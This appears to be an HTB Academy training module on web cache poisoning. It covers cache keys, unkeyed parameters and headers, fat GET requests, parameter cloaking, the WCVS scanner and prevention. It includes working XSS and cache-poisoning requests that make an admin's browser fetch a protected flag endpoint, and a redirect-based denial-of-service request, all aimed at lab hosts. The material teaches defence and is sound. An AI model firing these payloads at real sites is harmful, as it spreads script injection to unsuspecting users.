<!-- htb-academy-module: 189 -->

# Introduction to HTTP Misconfigurations

---

With billions of devices relying on it every day, HTTP is one of the most utilized protocols on the Internet. Today, web application security constitutes one of the most vital aspects of Cybersecurity, as it is essential not only to examine a web application in isolation but also to view it holistically in a real-world deployment, which includes systems such as web servers and web caches that introduce additional complexity and, therefore, an increased attack surface.

In this module, we will cover three HTTP attacks that are common in modern web applications. We will discuss these attacks in detail, including how to detect, exploit, and prevent them.

Web services used by many users use web caches to improve performance by reducing the load on the web server. Web caches sit between the client and the web server. They cache resources locally after retrieving them from the web server, allowing them to serve the same resource from local storage on subsequent requests. Thus, the resources do not need to be requested from the web server, reducing its load. This module will discuss vulnerabilities that can arise when web servers utilize web caches.

The HTTP `Host` header has been present in HTTP requests since HTTP/1.1. It specifies the server's hostname and, optionally, the port to which the request is sent. When web servers host multiple web applications, the host header is used to determine which application the request targets, and the response is served accordingly. In this module, we will discuss vulnerabilities that can arise from improper handling of the Host header in web applications.

Since HTTP is a stateless protocol, sessions are required to provide context for requests. For instance, HTTP sessions are used to perform authenticated actions without sending credentials with every request. The web application typically identifies the user by their session ID, which the user provides in a session cookie in most cases. On the server side, user information is stored in session variables associated with the corresponding session ID. The last part of this module focuses on vulnerabilities that result from improper handling of session variables.

---

## HTTP Attacks

#### Web Cache Poisoning

The first HTTP attack discussed in this module is [Web Cache Poisoning](https://owasp.org/www-community/attacks/Cache_Poisoning). This attack exploits misconfigurations in web caches, combined with other vulnerabilities in the underlying web application, to target unsuspecting users. Depending on the specific vulnerability, it might be sufficient for a victim to simply access the targeted website to be exploited. Web cache poisoning can also lead to otherwise unexploitable vulnerabilities being weaponized to target a massive number of potential victims.

#### Host Header Attacks

The second type of attack discussed in this module is a [Host Header Attack](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/17-Testing_for_Host_Header_Injection). The HTTP host header contains the domain name of the requested resource and is used to tell the server which domain a user wants to access. This is required when a single server serves multiple domains or subdomains, enabling the server to identify the targeted application. Host header attacks exploit vulnerabilities in the handling of the host header. More specifically, if a web application uses the host header for authorization checks or to construct absolute links, an attacker may be able to manipulate the host header to bypass these checks or force the construction of malicious links.

#### Session Puzzling

The third and final attack covered in this module is [Session Puzzling](https://owasp.org/www-community/vulnerabilities/Session_Variable_Overloading). Since HTTP is a stateless protocol, session variables are necessary to keep track of a wide variety of actions commonly performed in web applications, including authentication. Session puzzling is a vulnerability that results from improper handling of session variables and can lead to authentication bypasses or account takeover. In particular, session puzzling can result from reusing the same session variable across different processes, prematurely populating session variables, or using insecure default values for session variables.


# Introduction to Web Cache Poisoning

Web cache poisoning is an advanced attack vector that forces a web cache to serve malicious content to unsuspecting users visiting the vulnerable site. Web caches are often used in the deployment of web applications for performance reasons, as they reduce the load on the web server. By exploiting web cache poisoning, an attacker can deliver malicious content to a large number of users. Web cache poisoning can also be used to exacerbate the severity of vulnerabilities in web applications. For instance, it can be used to deliver reflected XSS payloads to all users who visit the website, thereby eliminating the need for user interaction, which is usually required to exploit such vulnerabilities.

Commonly used web caches include [Varnish](https://www.varnish.org/), [Nginx](https://nginx.org/), and [Squid](http://www.squid-cache.org/).

---

## Inner Workings of Web Caches

#### Benefits of Caching

When providing a web service used by a large number of users, scalability is crucial. The more users use the service, the greater the load is on the web server. To reduce the web server load and distribute users between redundant web servers, `Content Delivery Networks (CDNs)` and reverse proxies can be used.

Web caches are a part of this performance-enhancing infrastructure. They are located between the client and the server and serve content from their local storage, rather than requesting it from the web server. If a client requests a resource that is not stored in the web cache, the resource will be requested from the web server. The web cache then stores the resource locally and is thus able to respond to any future requests for that resource without needing to fetch it from the web server. Web caches typically store resources for a limited time window, allowing changes to propagate once the cache has been refreshed.

#### How do Web Caches work?

As discussed above, web caches store resources to reduce the load on the web server. These can be static resources, such as stylesheets or script files, but also dynamic responses generated by the web server based on user-supplied data, such as search queries. To serve cached resources, the web cache must be able to distinguish between requests to determine whether two requests can be served the same cached response or if a fresh response needs to be fetched from the web server.

Just comparing requests byte-by-byte to determine whether they should be served the same response is highly inefficient, as different browsers send different headers that do not directly influence the response, for instance, the `User-Agent` header. Furthermore, web browsers commonly populate the `Referer` header to inform the web server from where a resource was requested; however, in most cases, this does not directly influence the response.

To circumvent these issues, web caches use only a subset of request parameters to determine whether two requests should be served the same response. This subset is called `Cache Key`. In many default configurations, this includes the request path, the GET parameters, and the `Host` header. However, cache keys can be configured individually to include or exclude any HTTP parameters or headers, to work optimally for a specific web application.

Let's have a look at an example. Assuming the web cache is configured to use the default configuration of request path, GET parameters, and host header as the cache key, the following two requests would be served the same response.

```http
GET /index.html?language=en HTTP/1.1
Host: example.htb
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.5359.125 Safari/537.36
Accept: text/html
```

The second request has the same cache key and thus gets served the same response. The requests differ in the User-Agent header due to different operating systems and contain distinct `Accept` headers as well.

```http
GET /index.html?language=en HTTP/1.1
Host: example.htb
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 13_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.1 Safari/605.1.15
Accept: text/html,application/xhtml+xml,application/xml
```

However, if a third user requests the same page in a different language via the GET parameter `language`, the cache key is different (since the GET parameters are part of the cache key), thus the web cache serves a different response. This is obviously intended behavior, as otherwise all users would be served the same cached response in the same language, rendering the `language` parameter useless:

```http
GET /index.html?language=de HTTP/1.1
Host: example.htb
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 13_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.1 Safari/605.1.15
Accept: text/html
```

We distinguish between `keyed` parameters and `unkeyed` parameters. All parameters that are part of the cache key are called `keyed`, while all other parameters are `unkeyed`. For instance, in the above example, the User-Agent and Accept headers are unkeyed.

---

## Web Cache Configuration

To conclude this section, let's have a look at a sample Nginx config file that configures a simple web cache:

```bash
http {
  proxy_cache_path /cache levels=1:2 keys_zone=STATIC:10m inactive=24h max_size=1g;

  server {
    listen       80;

    location / {
      proxy_pass             http://172.17.0.1:80;
      proxy_buffering        on;
      proxy_cache            STATIC;
      proxy_cache_valid      2m;
      proxy_cache_key $scheme$proxy_host$uri$args;
      add_header X-Cache-Status $upstream_cache_status;
    }
  }
}
```

Here is a short explanation of the parameters. For a more detailed overview, have a look at the Nginx documentation [here](https://nginx.org/en/docs/http/ngx_http_proxy_module.html):

- `proxy_cache_path` sets general parameters of the cache, like the storage location
- `proxy_pass` sets the location of the web server
- `proxy_buffering` enables buffering. This needs to be `on` for caching to work
- `proxy_cache` sets the name of the cache (as defined in `proxy_cache_path`)
- `proxy_cache_valid` sets the time after which the cache expires
- `proxy_cache_key` defines the cache key
- `add_header` adds the `X-Cache-Status` header to responses to indicate whether the response was cached

Now, if we request the same resource twice, we can see that the first response is not cached, while the second response is served from cache, as noted by the X-Cache-Status header in the response:

![HTTP GET request to /index.php on webcache.htb. Response is 302 Found with Location: index.php?language=en and X-Cache-Status: MISS.](images/module-189-002.png)

![HTTP GET request to /index.php on webcache.htb. Response is 302 Found with Location: index.php?language=en and X-Cache-Status: HIT.](images/module-189-001.png)

The cache key can be configured to only include certain GET parameters by modifying the configuration like so:

```bash
<SNIP>
proxy_cache_key $scheme$proxy_host$uri$arg_language;
<SNIP>
```

With this configuration, only the `language` parameter is keyed, while all other GET parameters are unkeyed. This results in two requests to `/index.html?language=de&timestamp=1` and `/index.html?language=de&timestamp=2` being served the same cached response.


# Identifying Unkeyed Parameters

In a web cache poisoning attack, we want to force the web cache to serve malicious content to other users. To do so, we need to identify unkeyed parameters that we can use to inject a malicious payload into the response. The parameter to deliver the payload must be unkeyed, as keyed parameters must remain the same when the victim accesses the resource. This would mean the victim has to send the malicious payload themselves, effectively resulting in a scenario similar to reflected XSS.

As an example, consider a web application vulnerable to reflected XSS through the `ref` parameter. It also supports multiple languages in a `language` parameter. Let's also assume that the ref parameter is unkeyed, while the language parameter is keyed. In this case, we can deliver the payload using the URL `/index.php?language=en&ref="><script>alert(1)</script>`. If the web cache then stores the response, we have successfully poisoned the cache, meaning all subsequent users who request the resource `/index.php?language=en` will be served our XSS payload. If the ref parameter were keyed, the victim's request would result in a different cache key, thus the web cache would not serve the poisoned response.

Thus, the first step in identifying web cache poisoning vulnerabilities is identifying unkeyed parameters. Another important takeaway is that web cache poisoning facilitates the exploitation of other vulnerabilities already present in the underlying web application, such as reflected XSS or host header vulnerabilities. In some cases, however, web cache poisoning can turn un-exploitable issues in a default/plain web server setting into exploitable vulnerabilities. It can also lead to vulnerabilities on its own, such as `Denial-of-Service`.

---


Unkeyed request parameters can be identified by observing whether a cached or fresh response was served. As discussed previously, request parameters include the path, GET parameters, and HTTP headers. Determining whether a response was cached can be hard. In our lab, the server informs us via the `X-Cache-Status` header; however, in a real-world setting, this may not be the case. Instead, we can achieve this manually by changing parameters and carefully observing the response. For instance, if we change a parameter value and the response remains the same, it indicates that the parameter is unkeyed and that we were served the same cached response twice. Let's start with a simple example to illustrate a cache poisoning scenario.

## Unkeyed GET Parameters

Our web application is a simple site displaying some text and allowing us to embed our own text:

![Simple Website page with navigation tabs for Home, Admin Area, and Flag. Contains a Lorem Ipsum text section, content input field, and news updates about performance improvements and multi-language support.](images/module-189-006.png)

The web application sets the GET parameter `language`, and our content is embedded via the `content` parameter. Let's investigate if either of those parameters is unkeyed. To do so, we first send an initial request with only the `language` parameter. The first request results in a cache miss, while the second response was cached (as indicated by the `X-Cache-Status` header in the response):

![HTTP GET request to /index.php?language=en on webcache.htb. Response is 200 OK with X-Cache-Status: HIT.](images/module-189-005.png)

When we now send a different value for the language parameter, we see that the response differs, and we get a cache miss. Therefore, the language parameter has to be keyed:

![HTTP GET request to /index.php?language=de on webcache.htb. Response is 200 OK with X-Cache-Status: MISS.](images/module-189-004.png)

We can apply the same logic to the `content` parameter. When we send the following series of requests, we can observe the following behavior:

- Request to `/index.php?language=test&content=HelloWorld` results in a cache miss
- The same request to `/index.php?language=test&content=HelloWorld` results in a cache hit
- Request to `/index.php?language=test&content=SomethingDifferent` results in a cache miss again

Since the third request triggers a cache miss, we can infer that the cache key was different from those of the first two requests. However, since only the `content` parameter differs, it must be keyed. Therefore, both the language and content parameters are keyed, so no luck here.

Further investigation of the web application reveals that attempting to access the admin panel and using the link to go back sets a third parameter called `ref`. Let's reapply our testing to determine if this parameter is keyed or unkeyed. We can observe the following behavior:

- Request to `/index.php?language=valuewedidnotusebefore&ref=test123` results in a cache miss
- The same request to `/index.php?language=valuewedidnotusebefore&ref=test123` results in a cache hit
- Request to `/index.php?language=valuewedidnotusebefore&ref=Hello` also results in a cache hit

This time, the third request also triggers a cache hit. Since the `ref` parameter is different, however, we know it must be unkeyed. Now we need to find out whether we can inject a malicious payload via the ref parameter.

Before we proceed, here are a few remarks on this technique for determining keyed and unkeyed parameters. It works well in our test environment; however, in a real engagement where the target site is potentially accessed by a large number of users during our testing, it is close to impossible to determine whether we received a cached response due to an unkeyed parameter or because another user's request resulted in the response being cached. We should therefore always use `Cache Busters` in a real-world engagement, which we will discuss in a later section.

Now, to determine whether the `ref` parameter is exploitable, we need to examine its impact on the response content. We can see that its value is reflected in the submission form:

![HTTP GET request to /index.php?language=test&ref=HelloWorld on webcache.htb. Response includes HTML with hidden input fields for language and ref, values set to "test" and "HelloWorld".](images/module-189-003.png)

Since no sanitization is applied, we can easily break out of the HTML element and trigger a reflected XSS like so:

```http
GET /index.php?language=unusedvalue&ref="><script>alert(1)</script> HTTP/1.1
Host: webcache.htb

```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> Remember to use a value for the language parameter that was never used before to avoid receiving a cached response.</p>
    </div>
</div>

This allows us to poison the cache for any user who browses the page in our targeted language. Our goal is to force an admin user to reveal the flag by requesting `/admin.php?reveal_flag=1`, which we are unauthorized to do. We are not going into detail about the XSS payload here, but we can achieve this with a payload similar to the following. For more details, check out the `Cross-Site Scripting (XSS)` module [here](https://academy.hackthebox.com/module/details/103).

```js
<script>var xhr=new XMLHttpRequest();xhr.open('GET','/admin.php?reveal_flag=1',true);xhr.withCredentials=true;xhr.send();</script>
```

This results in the following cache poisoning request, assuming our victim visits the site with the `language=de` parameter (after adding `">` for XSS injection):

```http
GET /index.php?language=de&ref=%22%3E%3Cscript%3Evar%20xhr%20=%20new%20XMLHttpRequest();xhr.open(%27GET%27,%20%27/admin.php?reveal_flag=1%27,%20true);xhr.withCredentials%20=%20true;xhr.send();%3C/script%3E HTTP/1.1
Host: webcache.htb

```

After poisoning the cache and waiting for a while, the admin should visit the site, trigger our XSS payload, and reveal the flag for us.


## Unkeyed Headers

As with unkeyed GET parameters, it can be common to find unkeyed HTTP headers that influence the web server's response. In the current web application, assume we found the custom HTTP header  `X-Backend-Server`, which seems to be a leftover debug header that influences the location from which a debug script is loaded:

![HTTP GET request to /index.php?language=en on webcache.htb with X-Backend-Server: testserver.htb. Response includes HTML with a script tag sourcing testserver.htb/debug/js/debug.js.](images/module-189-007.png)

We can apply the same methodology from before to determine that this header is unkeyed. Since this header is reflected without sanitization, we can also use it to exploit an XSS vulnerability. We can thus use the header to deliver the same payload as before with the following request:

```http
GET /index.php?language=de HTTP/1.1
Host: webcache.htb
X-Backend-Server: testserver.htb"></script><script>var xhr=new XMLHttpRequest();xhr.open('GET','/admin.php?reveal_flag=1',true);xhr.withCredentials=true;xhr.send();//

```


# Web Cache Poisoning Attacks

Web cache poisoning is typically used to exploit an underlying vulnerability in the web application and distribute it to a large number of users. This makes the exploitation of web cache poisoning very dependent on the specific web application. Additionally, poisoning the cache is often not a trivial task. In real-world scenarios, many users access the web application simultaneously with us. Therefore, when we request a page, it is most likely already cached, and we are only served the cached response. In these cases, we need to send our malicious request at the exact moment the cache expires so the web cache stores the response. Getting this timing right involves a lot of trial and error. However, it can be significantly easier if the web server provides information about the cache expiry.

---

## Exploitation & Impact of Web Cache Poisoning

#### XSS

The exploitation of web cache poisoning depends on the underlying issue in the web application itself. In the previous section, we saw an example of how web cache poisoning with an unkeyed GET parameter can be used to distribute reflected XSS vulnerabilities to unsuspecting users, eliminating the need for user interaction. Furthermore, we have observed that an XSS vulnerability via an unkeyed HTTP header, which was previously unexploitable on its own, can be weaponized through web cache poisoning. XSS is one of the most common ways to exploit web cache poisoning, although there are other methods as well.

#### Unkeyed Cookies

Another example is the exploitation of unkeyed cookies. Suppose a web application utilizes a user cookie to remember certain user choices, and this cookie is unkeyed. In that case, it can be used to poison the cache and force these choices upon other users. For instance, assume the `consent` cookie is used to remember whether the user consented to something being displayed on the page. If this cookie is unkeyed, an attacker could send the following request:

```http
GET /index.php HTTP/1.1
Host: webcache.htb
Cookie: consent=1;

```

If the response is cached, all users who visit the website are served the content as if they already consented. Similar attacks are possible if the web application uses unkeyed cookies to determine the layout of the application, for instance, in a `color=blue` cookie, or the language of the application in a `language=en` cookie. While these types of cache poisoning vulnerabilities do occur, they are often detected by website maintainers relatively quickly, since the cache is poisoned during everyday interaction with the website. For instance, if a user sets the layout to blue via the `color=blue` cookie and the response is cached, all subsequent requests from other users who have chosen a different color will still be served the blue layout. Therefore, it is clear that something is not working correctly in these cases.

#### Denial-of-Service

Another type of web cache poisoning vulnerability revolves around the host header. We will delve into host header attacks in more detail in the upcoming section, so we will not discuss them further here. However, we can consider a scenario in which web cache poisoning can lead to a `Denial-of-Service (DoS)` attack. Consider a setting where a faulty web cache includes the host header in its cache key, but applies normalization before caching by stripping the port. The underlying web application then uses the host header to construct an absolute URL for a redirect. A request similar to this:

```http
GET / HTTP/1.1
Host: webcache.htb:80

```

would result in a response like this:

```http
HTTP/1.1 302 Found
Location: http://webcache.htb:80/index.php
```

While the port is present in the response, it is not included in the cache key due to the flawed behavior of the web cache. Thus, we could execute a DoS attack by sending the following request:

```http
GET / HTTP/1.1
Host: webcache.htb:1337

```

If the response is cached, all users who try to access the site are redirected to port `1337`. Since the web application runs on port `80`, the users are unable to access the site.

#### Remarks

One of the most challenging aspects of web cache poisoning is ensuring that a malicious response is cached. When many users use a website, it is unlikely that the cache is empty when we send our malicious payload, meaning we receive an already cached response, and our request never hits the web server. 

A client can ask a cache to fetch a fresh copy by supplying the `Cache-Control: no-cache` header in the request. However, whether the cache respects the header depends on the deployed configuration. If the cache serves a fresh copy, we can force our request to hit the web server even if there is a cached entry with the same cache key. If this does not work, we could also try the deprecated `Pragma: no-cache` header.

However, these headers cannot be used to force the web cache to refresh the stored copy. To force our poisoned response to be cached, we need to wait until the current cache expires and then time our request correctly so that it is cached. This involves a lot of guesswork. However, in some cases, the server informs us about how long a cached resource is considered fresh. We can check the `Cache-Control` header in the response to see how many seconds the response remains fresh. If the response also includes an `Age` header, we may be able to calculate the exact time at which the cache expires.

#### Impact

The impact of web cache poisoning is difficult to generalize. It depends heavily on the vulnerability that can be exploited, how reliably the attacker can poison the cache, how long the payload is cached for, and how many potential victims access the page within that time frame. 

The impact can also depend on the cache configuration. If specific HTTP headers, such as the `User-Agent` header, are included in the cache key, an attacker must poison the cache for each target group separately, because the web cache will serve different cached responses for different User-Agents.

---

## Cache Busters

In real-world scenarios, we must ensure that our poisoned response is not served to any actual users of the web application. We can achieve this by adding a `cache buster` to all our requests. A cache buster is a unique parameter value that only we use to guarantee a unique cache key. Since we have a unique cache key, only we get served the poisoned response, and no real users are affected. 

As an example, let's revisit the web application from the previous section. We know that the admin user is German and thus visits the website using the `language=de` parameter. To ensure that he does not receive a poisoned response until we complete our payload, we should use a cache buster in the language parameter to avoid affecting the admin user. For instance, when we determined that the `ref` parameter is unkeyed, we built a proof of concept for the XSS. We did this using the following request:

```http
GET /index.php?language=unusedvalue&ref="><script>alert(1)</script> HTTP/1.1
Host: webcache.htb

```

Since the value we send in the language parameter is unique and no real user would ever set it, it serves as our cache buster.

Please note that we must use a different cache buster in a follow-up request, as the cache key with the `language=unusedvalue` parameter already exists due to our previous request. Therefore, we need to adjust the value of the language parameter slightly to obtain a new, unique, and unused cache key.


# Advanced Cache Poisoning Techniques

In the previous sections, we have discussed basic techniques for identifying and exploiting web cache poisoning vulnerabilities. In this section, we will discuss two advanced web cache poisoning techniques that exploit misconfigurations in the web server to make otherwise secure configurations vulnerable.

---

## Fat GET

Fat GET requests are HTTP GET requests that contain a request body. Since GET parameters are, by specification, sent as part of the query string, it might be weird to think that GET requests can contain a request body. However, any HTTP request can contain a request body, regardless of the method used. In the case of a GET request, the message body has no meaning, which is why it is rarely used. We can confirm this in the [RFC 7231](https://www.rfc-editor.org/rfc/rfc7231#section-4.3.1) which states in section 4.3.1:

```txt
A payload within a GET request message has no defined semantics;
sending a payload body on a GET request might cause some existing implementations to reject the request.
```

Therefore, a request body is explicitly allowed; however, it should not have any effect. Thus, the following two GET requests are semantically equivalent:

```http
GET /index.php?param1=Hello&param2=World HTTP/1.1
Host: fatget.wcp.htb

```

and

```http
GET /index.php?param1=Hello&param2=World HTTP/1.1
Host: fatget.wcp.htb
Content-Length: 10

param3=123
```


If the web server is misconfigured or implemented incorrectly, it may parse parameters from the request body of GET requests, though, which can lead to web cache poisoning attack vectors that would otherwise be unexploitable.

Let's explore our example web application. It is the same web application as in the previous section; however, this time the `ref` GET parameter is keyed, so we cannot execute the same web cache poisoning attack as before. Let's investigate if the web server supports fat GET requests. To do so, we can send a request similar to the following:

```http
GET /index.php?language=en HTTP/1.1
Host: fatget.wcp.htb
Content-Length: 11

language=de
```

The `language` GET parameter is set to English, so we would expect the page to display English text. However, upon inspection, the response contains German text. The web server appears to support fat GET requests and even prefers the parameter sent in the request body over the actual GET parameter. Now we need to confirm if this creates a discrepancy between the web cache and the web server. To do so, we can send the following request:

```http
GET /index.php?language=en HTTP/1.1
Host: fatget.wcp.htb

```

We should now receive a cache hit, and the web cache returns the German page, even though we set the language parameter to English. This means our first request poisoned the cache with our injected fat GET parameter, but the web cache correctly uses the GET parameter in the URL to determine the cache key. We can use this flaw in the web server to exploit web cache poisoning.

After confirming that the reflected XSS vulnerability in the `ref` parameter remains present, we can exploit web cache poisoning to escalate it into a stored XSS vulnerability that forces the admin user to reveal the flag for us, just as we did in the previous section. Since the ref parameter is now keyed, we need to set it in a fat GET request with the following request:

```http
GET /index.php?language=de HTTP/1.1
Host: fatget.wcp.htb
Content-Length: 142

ref="><script>var xhr = new XMLHttpRequest();xhr.open('GET', '/admin.php?reveal_flag=1', true);xhr.withCredentials = true;xhr.send();</script>
```

This should poison the cache for us. We can confirm this by sending the following request. We can see that we get a cache hit and the response contains our poisoned payload:

![HTTP GET request to /index.php?language=de on fatget.wcp.htb. Response includes HTML with a hidden input for language and a script making an XMLHttpRequest to /admin.php?reveal_flag=1 with credentials.](images/module-189-008.png)

After waiting for a while, the admin user should access the page, execute our injected XSS payload, and reveal the flag for us.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> Fat GET requests are typically a misconfiguration in the web server, not in the web application itself. </p>
    </div>
</div>

---

## Parameter Cloaking

Another type of misconfiguration that can make a setup vulnerable to web cache poisoning is parameter cloaking. Just like with fat GET requests, the goal is to create a discrepancy between the web server and the web cache so that the cache uses a different parameter for the cache key than the server uses to serve the response. The idea is thus the same as with fat GET requests.

To exploit parameter cloaking, the web cache needs to parse parameters differently from the web server. In the following, we will examine a real-world vulnerability in the Python web framework [Bottle](https://bottlepy.org/docs/dev/), which was disclosed under [CVE-2020-28473](https://nvd.nist.gov/vuln/detail/CVE-2020-28473). As we can see from the vulnerability description, Bottle allows a semicolon to separate different URL parameters. As an example, let's consider a GET request to `/test?a=1;b=2`. Since Bottle treats the semicolon as a separation character, it sees two GET parameters: `a` with a value of `1` and `b` with a value of `2`. The web cache, on the other hand, only sees one GET parameter `a` with a value of `1;b=2`. Let's examine how we can exploit this to achieve web cache poisoning.

We can apply the knowledge from the previous sections to determine the following key points:

- The parameters `language`, `content`, and `ref` are keyed
- The reflected XSS vulnerabilities in the parameters `content` and `ref` are still present

Now, let's create a discrepancy between the web cache and the web server by exploiting the vulnerability discussed above. To do so, we need an unkeyed parameter. In this case, we can assume that the parameter `a` is unkeyed with the methodology discussed previously; thus, we will be using that parameter. We can create a proof of concept with the following request:

```http
GET /?language=en&a=b;language=de HTTP/1.1
Host: cloak.wcp.htb

```

The response displays the German text, despite the request containing the `language=en` parameter. Let's investigate why this happens. The web cache sees two GET parameters: `language` with the value `en` and `a` with the value `b;language=de`. On the other hand, Bottle sees three parameters: `language` with the value `en`, `a` with the value `b`, and `language` with the value `de`. Since Bottle prefers the last occurrence of each parameter, the value `de` overrides the value for the language parameter. Thus, Bottle serves the response containing the German text. Since the parameter `a` is unkeyed, the web cache stores this response for the cache key `language=en`. We can send the following follow-up request to confirm that the cache was poisoned:

```http
GET /?language=en HTTP/1.1
Host: cloak.wcp.htb

```

The response should now be a cache hit and contain the German text. Thus, we successfully poisoned the cache.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> To poison the cache with parameter cloaking, we need to "hide" the cloaked parameter from the cache key by appending it to an unkeyed parameter. </p>
    </div>
</div>


Now, let's build an XSS exploit that forces the admin user to reveal the flag for us, just like we did before. Since Bottle treats the semicolon as a separation character, we need to URL-encode all occurrences of the semicolon in our payload:

```http
GET /?language=de&a=b;ref=%22%3E%3Cscript%3Evar%20xhr%20=%20new%20XMLHttpRequest()%3bxhr.open(%27GET%27,%20%27/admin?reveal_flag=1%27,%20true)%3bxhr.withCredentials%20=%20true%3bxhr.send()%3b%3C/script%3E HTTP/1.1
Host: cloak.wcp.htb

```

After sending this request and confirming our payload has been cached for the URL `/?language=de`, the admin should trigger our exploit, and the flag should be revealed after a few seconds.


# Tools & Prevention

After discussing different ways to identify and exploit web cache poisoning vulnerabilities, let's examine the tools we can use to assist us in this process. Afterward, we will discuss ways to protect ourselves from web cache poisoning.

---

## Tools of the Trade

One of the most important tasks when searching for web cache poisoning vulnerabilities is identifying which request parameters are keyed and which are unkeyed. We can use the [Web-Cache-Vulnerability-Scanner (WCVS)](https://github.com/Hackmanit/Web-Cache-Vulnerability-Scanner) to help us identify web cache poisoning vulnerabilities. The tool can be downloaded from the GitHub release page. Afterward, we need to unpack it and run the binary:

```shell
tar xzf web-cache-vulnerability-scanner_1.1.0_linux_amd64.tar.gz

./wcvs -h
Published by Hackmanit under http://www.apache.org/licenses/LICENSE-2.0
Author: Maximilian Hildebrand
Repository: https://github.com/Hackmanit/Web-Cache-Vulnerability-Scanner
Blog Post: https://hackmanit.de/en/blog-en/145-web-cache-vulnerability-scanner-wcvs-free-customizable-easy-to-use
Version: 1.1.0

Usage: Web-Cache-Vulnerability-Scanner(.exe) [options]
<SNIP>
```

WCVS comes with a header and a parameter wordlist, which it uses to identify parameters that are keyed/unkeyed. The tool also automatically adds a cache buster to each request, so we don't have to worry about accidentally poisoning other users' responses. We can run a simple scan of a web application by specifying the URL in the `-u` parameter. Since the web application redirects us and sets the GET parameter `language=en`, we also have to specify this GET parameter with the `-sp` flag. Lastly, we want to generate a report which we can tell WCVS to do with the `-gr` flag:

```shell
./wcvs -u http://simple.wcp.htb/ -sp language=en -gr

Published by Hackmanit under http://www.apache.org/licenses/LICENSE-2.0
Author: Maximilian Hildebrand                  
Repository: https://github.com/Hackmanit/Web-Cache-Vulnerability-Scanner

WCVS v1.1.0 started at 2023-01-16_13-07-39
Exported report ./2023-01-16_13-07-39_WCVS_Report.json                       

Testing website(1/1): http://simple.wcp.htb/
===============================================================
[*] The default status code was set to 200
X-Cache header was found: [HIT]
[*] Parameter cb as Cachebuster was successful (Parameter)

<SNIP>

 --------------------------------------------------------------
| Query Parameter Poisoning
 --------------------------------------------------------------
Testing 6453 parameters
[*] parameter ref: Response Body contained 793369015723

[+] Query Parameter ref was successfully poisoned! cb: 829054467467 poison: 793369015723
[+] URL: http://simple.wcp.htb/?language=en&ref=793369015723&cb=829054467467
[+] Reason: Response Body contained 793369015723

[*] parameter content: Response Body contained 310018647831

<SNIP>

Successfully finished the scan
Duration: 4.161175751s

Exported report ./2023-01-16_13-07-39_WCVS_Report.json
```

We can see that the tool identified a web cache poisoning with the query parameter `ref`. If we look at the JSON report that WCVS generated for us, we can see the proof of concept request:

```json
{
    "technique": "Parameters",
    "hasError": false,
    "errorMessages": null,
    "isVulnerable": true,
    "requests": [
        {
            "reason": "Response Body contained 793369015723",
            "request": "GET /?language=en&ref=793369015723&cb=829054467467 HTTP/1.1\r\nHost: simple.wcp.htb\r\nUser-Agent: WebCacheVulnerabilityScanner v1.1.0\r\nAccept-Encoding: gzip\r\n\r\n",
            "response": ""
        }
    ]
}
```

The tool can also help us identify more advanced web cache poisoning vulnerabilities that require the exploitation of fat GET requests or parameter cloaking:

```shell
./wcvs -u http://fatget.wcp.htb/ -sp language=en -gr

Published by Hackmanit under http://www.apache.org/licenses/LICENSE-2.0
Author: Maximilian Hildebrand
Repository: https://github.com/Hackmanit/Web-Cache-Vulnerability-Scanner

WCVS v1.1.0 started at 2023-01-16_13-11-27
Exported report ./2023-01-16_13-11-27_WCVS_Report.json

Testing website(1/1): http://fatget.wcp.htb/
===============================================================
[*] The default status code was set to 200
X-Cache header was found: [HIT] 
[*] Parameter cb as Cachebuster was successful (Parameter)

<SNIP>

 --------------------------------------------------------------
| Header Poisoning
 --------------------------------------------------------------
Testing 1118 headers
[*] header X-Forwarded-For: Response Body contained 597432626193

[+] Header X-Forwarded-For was successfully poisoned! cb: 462430597938 poison: 597432626193
[+] URL: http://fatget.wcp.htb/?language=en&cb=462430597938
[+] Reason: Response Body contained 597432626193

 --------------------------------------------------------------
| Query Parameter Poisoning
 --------------------------------------------------------------
Testing 6453 parameters
[*] parameter content: Response Body contained 760586234669
[*] parameter language: Response Body contained 444963046400
[*] parameter ref: Response Body contained 249379008568


<SNIP>

 --------------------------------------------------------------
| Fat GET Poisoning
 --------------------------------------------------------------
The following parameters were found to be impactful and will be tested for parameter cloaking: [content language ref]
Testing now simple Fat GET
[*] simple Fat GET: Response Body contained 403050686217
[*] simple Fat GET: Response Body contained 109494546308

[+] Query Parameter ref was successfully poisoned via simple Fat GET! cb: 648685976887 poison:403050686217
[+] URL: http://fatget.wcp.htb/?language=en&cb=648685976887
[+] Reason: Response Body contained 403050686217


[+] Query Parameter language was successfully poisoned via simple Fat GET! cb: 538379057207 poison:109494546308
[+] URL: http://fatget.wcp.htb/?language=en&cb=538379057207
[+] Reason: Response Body contained 109494546308


<SNIP>

Successfully finished the scan
Duration: 2.298046093s

Exported report ./2023-01-16_13-11-27_WCVS_Report.json
```

This time, WCVS identified a web cache poisoning vulnerability via an HTTP header as well as a fat GET cache poisoning vulnerability.

---

## Web Cache Poisoning Prevention

Due to their complex nature, preventing web cache poisoning vulnerabilities is no easy task. In some settings, backend developers may be unaware that a web cache is present in front of the web server in the actual deployment environment. Furthermore, the administrators configuring the web cache and the cache key might be different people from the backend developers. This can introduce hidden, unkeyed parameters that the web application uses to alter the response, creating potential web cache poisoning vectors.

Configuring the web cache properly depends highly on the web server and web application it is combined with. Thus, we need to ensure the following things:

- Do not use the default web cache configuration. Configure the web cache properly according to your web application's needs
- Ensure that the web server does not support fat GET requests
- Ensure that every request parameter that influences the response in any way is keyed
- Keep the web cache and web server up to date to prevent bugs and other vulnerabilities, which can potentially result in discrepancies in request parsing, leading to parameter cloaking
- Ensure that all client-side vulnerabilities, such as XSS, are patched even if they are not exploitable in a classical sense (for instance, via reflected XSS). This may be the case if a custom header is required. Web cache poisoning can make these vulnerabilities exploitable, so it is important to patch them

